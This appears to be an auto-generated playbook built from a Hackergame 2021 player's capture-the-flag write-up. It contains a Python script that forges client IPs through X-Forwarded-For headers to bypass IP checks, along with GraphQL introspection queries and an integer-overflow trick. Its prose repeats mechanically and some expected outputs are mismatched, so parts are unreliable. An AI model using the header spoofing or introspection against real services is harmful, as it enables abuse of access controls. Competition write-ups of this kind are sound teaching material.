# iyume

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-588BA28150E691D4`
> Repository: USTC-Hackergame/hackergame2021-writeups
> Original path: players/iyume/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2021-writeups/blob/080dd9779d857ac1f1483688c8b1892b038f6da2/players/iyume/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

类型: web 耗时: 20s 进入网页，首先点一下 next，发现 url 变成了 http://{target_ip}:10000/?page=1。马上可以想到 query parameter page 是时间戳。 直接进入 Python Interpreter，执行 此时不知道时间戳是 9 位还是 13 位的，但是先把 9 位的拿上去试试。 exp: http://{target_ip}:10000/?page=1635489757 得到 <REDACTED_FLAG>

## Concept

类型: web 耗时: 20s 进入网页，首先点一下 next，发现 url 变成了 http://{target_ip}:10000/?page=1。马上可以想到 query parameter page 是时间戳。 直接进入 Python Interpreter，执行 此时不知道时间戳是 9 位还是 13 位的，但是先把 9 位的拿上去试试。 exp: http://{target_ip}:10000/?page=1635489757 得到 <REDACTED_FLAG>

## Objective

Reproduce the documented solution for iyume and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. 签到
- 2. 进制十六 -- 参上
- 5. 卖瓜
- 6. 透明的文件

## Tools

python, objdump, audacity

## Phases

### analysis: 1. 签到

类型: web 耗时: 20s 进入网页，首先点一下 next，发现 url 变成了 http://{target_ip}:10000/?page=1。马上可以想到 query parameter page 是时间戳。 直接进入 Python Interpreter，执行 此时不知道时间戳是 9 位还是 13 位的，但是先把 9 位的拿上去试试。 exp: http://{target_ip}:10000/?page=1635489757 得到 <REDACTED_FLAG>

```python
>>> import time
>>> time.time()
1635489757.9277494
```

### analysis: 2. 进制十六 -- 参上

类型: general 耗时: 2min hex to ascii，搞定！ 时间主要花费在把图里的 hex 一个个手动提取出来了。 打开解释器 <REDACTED_FLAG>

```python
>>> ''.join([chr(i) for i in (0x7b,0x59,0x30,0x55,0x5f,0x53,0x48,0x30,0x55,0x31,0x44,0x5f,0x6b,0x6e,0x30,0x77,0x5f,0x48,0x30,0x57,0x5f,0x74,0x30,0x5f,0x43,0x30,0x6e,0x76,0x33,0x72,0x74,0x5f,0x48)])
'{Y0U_SH0U1D_kn0w_H0W_t0_C0nv3rt_H'
>>> ''.join([chr(i) for i in (0x45,0x58,0x5f,0x74,0x6f,0x5f,0x54,0x65,0x78,0x54,0x7d,0x20,0x46,0x6f,0x72)])
'EX_to_TexT} For'
```

### analysis: 5. 卖瓜

类型: web 耗时: 1h 严格来说不算 web 题。偏 misc。 首先 f12，发现 input 设置了 min，给它改成 -1 并把 value 设为 -1，提交后跳转到一个纯文本页面: 操作无效：不能放负数个瓜。点击这里回到主页。 然后尝试把 type 改成 text，依次输入 -1, 1+1, 1.5, '1'.'1' 发现都没有得到预期行为，因此 value 的简单 payload 是行不通的。 然后注意到 input 框的命名是 b6, b9 的形式，那尝试改成 b2 或者其他数字是否能提交不同斤数的瓜，提交后 trackback 马上显示了出来。 比赛第一天我以为这是 php 代码漏洞注入题，然后就没做了。 比赛第二天题目解的都差不多了，实在没有题可以解了。回来看这题的时候，随便输了几个大数字，然后发现，我超，原来有 overflow！ （下面以 b6 代指 6 斤瓜，b9 代指 9 斤瓜） 仔细摸索了一下，可以发现 电子枰上的数字是 bigint b6 合算斤数高于 int64 会被当成 0 b9 输入为 1024819115206086200 时，电子枰正确地加上

**Expected:** Warning: Undefined array key "b6" in /mnt/app/index.php on line 63

Warning: Cannot modify header information - headers already sent by (output started at /mnt/app/index.php:63) in /mnt/app/index.php on line 69

### analysis: 6. 透明的文件

类型: general 耗时: 30min 打开文件，大概长下面这样，行数 1，有 17590 个字符。 作为一个熟悉 Linux 的人不可能不知道上面这个是什么，所以我一眼认出来了这是 bash colorize prompt 不知道的人可以看 这里/Prompt_customization_(%E7%AE%80%E4%BD%93%E4%B8%AD%E6%96%87)) 之前我写过 oh-my-posh 的 终端美化，而在这之前我都是使用原始的 PS1 来控制 prompt 的。 了解文件内容: 一个颜色标识符应该形如 \e[m，而颜色的结束标识符为 \e[39m 一个光标跳转标识符应该形如 \e[,H，表示将光标移动到 行、 列 再看源文件，显然缺少了 \e 这个前缀；没有看到 set background 的代码，那么就把 换成可辨识字符即可。 文件修复: 将 [ 全部替换为 \e[ 或者 \003[ 将 （空格） 全部替换为 # 文件修好啦。进入 shell ^w 搜索 export ps1，或者在最后一行添加 export PS1="" 如果原来有内容的话，建议注释掉而不要删

```bash
nano ~/.bashrc
```

**Expected:** [0;0H[20;58H[8;34H[13;27H[4;2H[38;2;1;204;177m [39m[14;10H[20;51H[23;4H[12;2H[38;2;2;207;173m [39m[19;61H[9;12H[22;8H[20;2H[38;2;3;210;169m [39m[3;23H[8;68H[19;10H[4;3H[38;2;4;214;165m

### analysis: 6. 透明的文件 (command 2)

类型: general 耗时: 30min 打开文件，大概长下面这样，行数 1，有 17590 个字符。 作为一个熟悉 Linux 的人不可能不知道上面这个是什么，所以我一眼认出来了这是 bash colorize prompt 不知道的人可以看 这里/Prompt_customization_(%E7%AE%80%E4%BD%93%E4%B8%AD%E6%96%87)) 之前我写过 oh-my-posh 的 终端美化，而在这之前我都是使用原始的 PS1 来控制 prompt 的。 了解文件内容: 一个颜色标识符应该形如 \e[m，而颜色的结束标识符为 \e[39m 一个光标跳转标识符应该形如 \e[,H，表示将光标移动到 行、 列 再看源文件，显然缺少了 \e 这个前缀；没有看到 set background 的代码，那么就把 换成可辨识字符即可。 文件修复: 将 [ 全部替换为 \e[ 或者 \003[ 将 （空格） 全部替换为 # 文件修好啦。进入 shell ^w 搜索 export ps1，或者在最后一行添加 export PS1="" 如果原来有内容的话，建议注释掉而不要删

```bash
source ~/.bashrc
clear
```

**Expected:** [0;0H[20;58H[8;34H[13;27H[4;2H[38;2;1;204;177m [39m[14;10H[20;51H[23;4H[12;2H[38;2;2;207;173m [39m[19;61H[9;12H[22;8H[20;2H[38;2;3;210;169m [39m[3;23H[8;68H[19;10H[4;3H[38;2;4;214;165m

### flag_recovery: 8. FLAG 助力大红包

类型: general 耗时: 2h 此题常规思路是绕过 ip 验证，只要绕过了就可以构造任意 ip 助力大红包。 非常规解法: 如果你或者你认识的人在 /8 每个子网都有代理机，包括 0.0.0.0/8（懂不懂什么叫人脉啊？），那你可以用最快（x）的方式结束此题。 回到常规解法，首先 f12 看助力按钮 可以得知点击按钮的时候，页面 post 了当前 ip，这是前端验证。 前端验证的绕过方法很简单，打开 hackbar，构造 Post data ip={target_ip}，执行后弹出警告 失败！检测到前后端检测 IPv4 地址不匹配，前端地址： {target_ip} ，后端地址： {target_ip} 。疑似地址伪造！。从这个 "温情提示" 可以看出前端成功绕过了。 接下来绕过后端验证，首先尝试伪造 http header，此处可以伪造的只有 X-Forwarded-For。这个 header 的作用是在代理访问时保留自己的源 ip 供服务器识别。 在 hackbar 选择 Add Header，添加 X-Forwarded-For: {target_ip}，Post data ip={target_ip}

Documented artifact:

    
    点击按钮，为您的好友助力

### flag_recovery: 8. FLAG 助力大红包 (command 2)

类型: general 耗时: 2h 此题常规思路是绕过 ip 验证，只要绕过了就可以构造任意 ip 助力大红包。 非常规解法: 如果你或者你认识的人在 /8 每个子网都有代理机，包括 0.0.0.0/8（懂不懂什么叫人脉啊？），那你可以用最快（x）的方式结束此题。 回到常规解法，首先 f12 看助力按钮 可以得知点击按钮的时候，页面 post 了当前 ip，这是前端验证。 前端验证的绕过方法很简单，打开 hackbar，构造 Post data ip={target_ip}，执行后弹出警告 失败！检测到前后端检测 IPv4 地址不匹配，前端地址： {target_ip} ，后端地址： {target_ip} 。疑似地址伪造！。从这个 "温情提示" 可以看出前端成功绕过了。 接下来绕过后端验证，首先尝试伪造 http header，此处可以伪造的只有 X-Forwarded-For。这个 header 的作用是在代理访问时保留自己的源 ip 供服务器识别。 在 hackbar 选择 Add Header，添加 X-Forwarded-For: {target_ip}，Post data ip={target_ip}

```python
import requests  # type: ignore
from time import sleep
from ipaddress import IPv4Address

url = 'http://{target_ip}:10888/invite/2a1abf61-fb9b-456d-bac7-1e14e138e2b2'

f_ip = '{}.1.1.1'

ip_set = {*()}

for i in range(1, 256):
    ip = f_ip.format(i)
    ip_set.add(ip)

while ip_set:
    for ip in ip_set.copy():
        sleep(1)
        response = requests.post(url, data={'ip': str(ip)}, headers={'X-Forwarded-For': str(ip)})
        content = response.content.decode()
        if '助力成功' in content or '重复' in content:
            ip_set.remove(ip)
            continue
    print({i.split('.', 1)[0] for i in ip_set})
    print(f'剩余 ip 数量: {len(ip_set)}')
```

### analysis: 9.1 轻度失忆

耗时: 30min 时间大多花在了阅读 ELF 文件结构 源代码编译时，字符串这样的常量会被存储在 .rodata 内，而分配了空间的变量会被存储在 .data 内，像是 extern 这种不分配空间的符号是没有占用的，.text 存储的是表达式之类的东西。 而此题提到 .rodata 和 .data 段都会被清除，那么目的就是不使用字符串常量和变量来输出 Hello world! 先编写一个简单的程序 gcc -o helloworld helloworld.c 编译出可执行文件 objdump -s helloworld 查看 ELF 文件结构 然后看下结构内的 .rodata 段 看到了 Hello world!，意料之内。 然后尝试编写 编译可执行然后看 .rodata 很好！没有 Hello world! 了。 把代码送上网页终端，得到 <REDACTED_FLAG>

```c
#include "stdio.h"

int main() {
    printf("Hello, world!");
    return 0;
}
```

**Expected:** Contents of section .rodata:
 2000 01000200 48656c6c 6f20776f 726c6421  ....Hello world!
 2010 00                                   .
...
Contents of section .rodata:
 2000 01000200                             ....

### analysis: 9.1 轻度失忆 (command 2)

耗时: 30min 时间大多花在了阅读 ELF 文件结构 源代码编译时，字符串这样的常量会被存储在 .rodata 内，而分配了空间的变量会被存储在 .data 内，像是 extern 这种不分配空间的符号是没有占用的，.text 存储的是表达式之类的东西。 而此题提到 .rodata 和 .data 段都会被清除，那么目的就是不使用字符串常量和变量来输出 Hello world! 先编写一个简单的程序 gcc -o helloworld helloworld.c 编译出可执行文件 objdump -s helloworld 查看 ELF 文件结构 然后看下结构内的 .rodata 段 看到了 Hello world!，意料之内。 然后尝试编写 编译可执行然后看 .rodata 很好！没有 Hello world! 了。 把代码送上网页终端，得到 <REDACTED_FLAG>

```c
#include "stdio.h"

int main() {
    putchar('H');
    putchar('e');
    putchar('l');
    putchar('l');
    putchar('o');
    putchar(',');
    putchar(' ');
    putchar('w');
    putchar('o');
    putchar('r');
    putchar('l');
    putchar('d');
    putchar('!');
    return 0;
}
```

**Expected:** Contents of section .rodata:
 2000 01000200 48656c6c 6f20776f 726c6421  ....Hello world!
 2010 00                                   .
...
Contents of section .rodata:
 2000 01000200                             ....

### analysis: 10. 图之上的信息

类型: web 耗时: 2h 我觉得是今年 hackergame 最有意思的一道题了，寓教于乐。 首先看看啥是 GraphQL 以及请求一个 GraphQL API 的 方法 再仔细翻看 GraphQL 文档，可以发现这么一个 特殊的页面。它提到了如何查询内部数据库的信息，根据这个页面首先尝试一下请求所有的 Type 下面的请求 Url 都是 http://{target_ip}:15001/graphql 打开 Postman 注意，你首先得访问 http://{target_ip}:15001/?token= 获取 cookie 才能使用 query 我这里使用 POST 的请求方法，你也可以使用 GET，无所谓 构造 Body，选择 json 然后发送 POST 请求 回显 发生了什么？这些返回是啥啊？？ GraphQL 设计了类型系统，一切皆为类型，一个 API 查询由简单类型构成，也可以由嵌套类型构成，但类型的字段最终分为基本 Int, String, Boolean。 上面的 payload 获取的就是所有的 type，其中包含了很多 GraphQL 内置的类型可以

Documented artifact:
{
    "query": "{__schema{<REDACTED_FLAG>}}"
}

### analysis: 10. 图之上的信息 (command 2)

类型: web 耗时: 2h 我觉得是今年 hackergame 最有意思的一道题了，寓教于乐。 首先看看啥是 GraphQL 以及请求一个 GraphQL API 的 方法 再仔细翻看 GraphQL 文档，可以发现这么一个 特殊的页面。它提到了如何查询内部数据库的信息，根据这个页面首先尝试一下请求所有的 Type 下面的请求 Url 都是 http://{target_ip}:15001/graphql 打开 Postman 注意，你首先得访问 http://{target_ip}:15001/?token= 获取 cookie 才能使用 query 我这里使用 POST 的请求方法，你也可以使用 GET，无所谓 构造 Body，选择 json 然后发送 POST 请求 回显 发生了什么？这些返回是啥啊？？ GraphQL 设计了类型系统，一切皆为类型，一个 API 查询由简单类型构成，也可以由嵌套类型构成，但类型的字段最终分为基本 Int, String, Boolean。 上面的 payload 获取的就是所有的 type，其中包含了很多 GraphQL 内置的类型可以

Documented artifact:
{
    "data": {
        "__schema": {
            "types": [
                {
                    "name": "Query"
                },
                {
                    "name": "GNote"
                },
                {
                    "name": "Int"
                },
                {
                    "name": "String"
                },
                {
                    "name": "GUser"
                },
                {
                    "name": "Boolean"
                },
                {
                    "name": "__Schema"
                },
                {
                    "name": "__Type"
                },
                {
                    "name": "__TypeKind"
                },
                {
                    "name": "__Field"
                },
                {
                    "name": "__InputValue"
                },
                {
                    "name": "__EnumValue"
                },
                {

### analysis: 10. 图之上的信息 (command 3)

类型: web 耗时: 2h 我觉得是今年 hackergame 最有意思的一道题了，寓教于乐。 首先看看啥是 GraphQL 以及请求一个 GraphQL API 的 方法 再仔细翻看 GraphQL 文档，可以发现这么一个 特殊的页面。它提到了如何查询内部数据库的信息，根据这个页面首先尝试一下请求所有的 Type 下面的请求 Url 都是 http://{target_ip}:15001/graphql 打开 Postman 注意，你首先得访问 http://{target_ip}:15001/?token= 获取 cookie 才能使用 query 我这里使用 POST 的请求方法，你也可以使用 GET，无所谓 构造 Body，选择 json 然后发送 POST 请求 回显 发生了什么？这些返回是啥啊？？ GraphQL 设计了类型系统，一切皆为类型，一个 API 查询由简单类型构成，也可以由嵌套类型构成，但类型的字段最终分为基本 Int, String, Boolean。 上面的 payload 获取的就是所有的 type，其中包含了很多 GraphQL 内置的类型可以

Documented artifact:
{
    "query": "{__type(name:\"GUser\"){name <REDACTED_FLAG>}}}"
}

## Source

- Repository: `USTC-Hackergame/hackergame2021-writeups`
- Path: `players/iyume/README.md`
- Commit: `080dd9779d857ac1f1483688c8b1892b038f6da2`
- URL: https://github.com/USTC-Hackergame/hackergame2021-writeups/blob/080dd9779d857ac1f1483688c8b1892b038f6da2/players/iyume/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
